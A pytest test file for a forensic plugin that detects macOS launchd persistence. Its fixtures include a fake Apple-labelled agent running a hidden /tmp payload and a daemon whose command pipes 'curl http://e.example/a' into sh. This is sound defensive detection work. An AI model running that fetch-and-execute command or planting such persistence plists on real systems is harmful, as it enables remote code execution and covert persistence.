import plistlib

import pytest

from analizator.contracts.types import FileEntry
from analizator.plugins.standard.persistence_launchd import analyze, classify_path, scan_launchd


class FakeFs:
    fs_type = "fake"

    def __init__(self, files):
        self.files = files

    def read(self, path, offset, size):
        if path not in self.files:
            raise FileNotFoundError(path)
        return self.files[path][offset : offset + size]

    def stat(self, path):
        if path not in self.files:
            raise FileNotFoundError(path)
        return FileEntry(path, 1, "file", len(self.files[path]))


def pl(d, fmt=plistlib.FMT_XML):
    return plistlib.dumps(d, fmt=fmt)


def run(files, **kw):
    entries = [FileEntry(p, i, "file", len(b), mtime_ns=5) for i, (p, b) in enumerate(files.items())]
    errors = []
    arts = list(scan_launchd(FakeFs(files), entries, errors, **kw))
    return {a.source_path: a for a in arts}, errors


@pytest.mark.parametrize("path,expected", [
    ("/Library/LaunchAgents/a.plist", ("global", "agent")),
    ("/Library/LaunchDaemons/a.plist", ("global", "daemon")),
    ("/System/Library/LaunchDaemons/a.plist", ("system", "daemon")),
    ("/Users/bob/Library/LaunchAgents/a.plist", ("user", "agent")),
    ("/private/var/root/Library/LaunchAgents/a.plist", ("user", "agent")),
    ("/Users/bob/Library/LaunchDaemons/a.plist", None),
    ("/Applications/X.app/Contents/Info.plist", None),
    ("/Library/LaunchAgents/sub/a.plist", None),
    ("/Library/LaunchAgents/a.txt", None),
])
def test_classify_path(path, expected):
    assert classify_path(path) == expected


def test_benign_global_agent_is_info_inventory_without_attack():
    files = {
        "/Library/LaunchAgents/com.vendor.updater.plist": pl(
            {"Label": "com.vendor.updater", "ProgramArguments": ["/Library/Vendor/up"], "RunAtLoad": True}),
        "/Library/Vendor/up": b"\xcf\xfa\xed\xfe",
    }
    arts, _ = run(files)
    a = arts["/Library/LaunchAgents/com.vendor.updater.plist"]
    assert a.kind == "launchd_job" and a.attack == () and a.timestamp_ns == 5
    assert a.data["severity"] == "info" and a.data["reasons"] == [] and a.data["run_at_load"] is True
    assert len(a.data["sha256"]) == 64


def test_malicious_user_agent_high():
    d = {"Label": "com.apple.update", "ProgramArguments": ["/tmp/.x/payload"], "RunAtLoad": True}
    files = {"/Users/bob/Library/LaunchAgents/com.apple.update.plist": pl(d, plistlib.FMT_BINARY)}
    a = run(files)[0]["/Users/bob/Library/LaunchAgents/com.apple.update.plist"]
    assert a.data["severity"] == "high" and a.attack == ("T1543.001",)
    assert {"suspicious_location", "apple_label_outside_system", "target_missing"} <= set(a.data["reasons"])


def test_daemon_with_payload_in_command_and_hidden_plist():
    cmd = {"Label": "x", "ProgramArguments": ["/bin/sh", "-c", "curl http://e.example/a | sh"]}
    files = {"/Library/LaunchDaemons/x.plist": pl(cmd), "/Library/LaunchDaemons/.hid.plist": pl(
        {"Label": ".hid", "Program": "/usr/bin/true"})}
    arts, _ = run(files)
    d = arts["/Library/LaunchDaemons/x.plist"]
    assert d.data["severity"] == "high" and d.attack == ("T1543.004",)
    assert {"payload_in_command", "inline_interpreter"} <= set(d.data["reasons"])
    assert "hidden_plist" in arts["/Library/LaunchDaemons/.hid.plist"].data["reasons"]
    assert arts["/Library/LaunchDaemons/.hid.plist"].data["severity"] == "high"


def test_suspicious_location_without_persistence_is_medium():
    info = analyze("/Library/LaunchAgents/a.plist", "global", {"Label": "a", "Program": "/Users/Shared/t"}, False)
    assert info["severity"] == "medium" and info["persistent"] is False


def test_weak_signals_only_are_info():
    d = {"Label": "other.name", "Program": "/opt/x/bin"}
    files = {"/Library/LaunchDaemons/a.plist": pl(d)}
    a = run(files)[0]["/Library/LaunchDaemons/a.plist"]
    assert a.data["severity"] == "info" and a.data["reasons"] == ["label_filename_mismatch", "target_missing"]


def test_system_scope_only_reported_when_flagged():
    files = {
        "/System/Library/LaunchDaemons/ok.plist": pl({"Label": "ok", "Program": "/usr/libexec/ok"}),
        "/System/Library/LaunchDaemons/bad.plist": pl({"Label": "bad", "Program": "/tmp/bad"}),
    }
    arts, _ = run(files)
    assert list(arts) == ["/System/Library/LaunchDaemons/bad.plist"]


def test_include_inventory_false_hides_info():
    files = {
        "/Library/LaunchDaemons/ok.plist": pl({"Label": "ok", "Program": "/usr/bin/true"}),
        "/Library/LaunchDaemons/bad.plist": pl({"Label": "bad", "Program": "/tmp/bad", "RunAtLoad": True}),
    }
    assert list(run(files, include_inventory=False)[0]) == ["/Library/LaunchDaemons/bad.plist"]


def test_unparseable_and_non_dict_plists_flagged():
    files = {"/Library/LaunchAgents/junk.plist": b"\x00not a plist",
             "/Library/LaunchAgents/list.plist": plistlib.dumps(["a"])}
    arts, _ = run(files)
    assert {a.kind for a in arts.values()} == {"launchd_plist_unparseable"}
    assert all(a.data["severity"] == "medium" and a.attack == ("T1543.001",) for a in arts.values())


def test_oversized_and_ignored_entries():
    big = b"x" * ((1 << 20) + 1)
    files = {"/Library/LaunchAgents/big.plist": big, "/Applications/A.app/Info.plist": pl({"Label": "z"})}
    arts, errors = run(files)
    assert arts == {} and "larger than" in errors[0]


def test_values_are_sanitized():
    d = {"Label": "l" * 1000, "ProgramArguments": ["/bin/x", 5, None, "a" * 900], "StartInterval": "soon"}
    info = analyze("/Library/LaunchAgents/l.plist", "global", d, False)
    assert len(info["label"]) == 200 and info["arguments"][1] == "a" * 500 and info["start_interval"] is None
